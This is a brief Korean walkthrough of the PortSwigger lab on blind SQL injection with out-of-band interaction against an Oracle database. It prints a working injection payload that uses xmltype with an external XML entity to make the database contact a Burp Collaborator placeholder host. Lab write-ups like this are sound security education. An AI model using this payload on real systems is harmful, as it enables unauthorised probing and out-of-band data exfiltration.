# Blind SQLi: OOB 상호작용

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

in-band로는 아무 신호도 못 얻을 때, DB가 **외부로 DNS 요청**을 보내게 해 인젝션을 확인한다.

## 정찰

Oracle이며, Burp Collaborator(또는 유사 OOB 서버) 주소로 조회를 유발한다.

## 풀이

Oracle의 XML 기능으로 외부 호스트를 조회시킨다.

```
xyz'||(SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-ID.oastify.com/"> %remote;]>'),'/l')
FROM dual)--
```

Collaborator에 DNS/HTTP 조회가 들어오면 OOB 인젝션 성공.

## 포인트

- 응답이 아니라 **외부 서버 로그**가 신호다.
- 비동기라 응답 지연과 무관하게 확인된다.
